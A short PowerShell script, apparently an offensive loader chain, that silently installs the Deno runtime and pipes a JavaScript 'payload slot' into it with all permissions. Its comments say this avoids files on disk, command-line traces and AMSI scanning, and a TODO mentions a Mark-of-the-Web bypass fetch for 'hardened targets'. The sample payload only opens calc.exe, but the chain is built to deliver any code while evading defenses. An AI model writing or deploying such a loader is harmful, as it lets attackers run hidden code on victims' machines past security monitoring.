# --- deno location: predictable winget alias --------------------------------
$deno = "$env:LOCALAPPDATA\Microsoft\WinGet\Links\deno.exe"

# --- 1) ensure deno exists ---------------------------------------------------
if (-not (Test-Path $deno)) {
    winget install --id DenoLand.Deno -e --silent --scope user`
        --accept-source-agreements --accept-package-agreements | Out-Null
}

# --- 2) bail out cleanly if still missing (do NOT crash the host process) ---
if (-not (Test-Path $deno)) {
    # TODO (hardened targets): fallback = operator's published ADODB/COM
    # no-MotW fetch downloading deno.exe directly, then point $deno at it.
    return
}

# --- 3) the payload slot ------------------------------------------------------
$js = @'
// --- benign chain test -------------------------------------------------
// --- benign chain test: open calc ---------------------------------------
console.log(`[js] deno ${Deno.version.deno} - spawning calc.exe`);

const child = new Deno.Command("calc.exe", {
  stdout: "null",
  stderr: "null",
}).spawn();

console.log(`[js] calc spawned (pid ${child.pid})`);
console.log("[js] deno exits now - calc survives (Windows does not cascade-kill)");
'@

# --- 4) pipe it into deno: no file, no cmdline content, no AMSI --------------
$js | & $deno run --allow-net --allow-sys --allow-env -A -
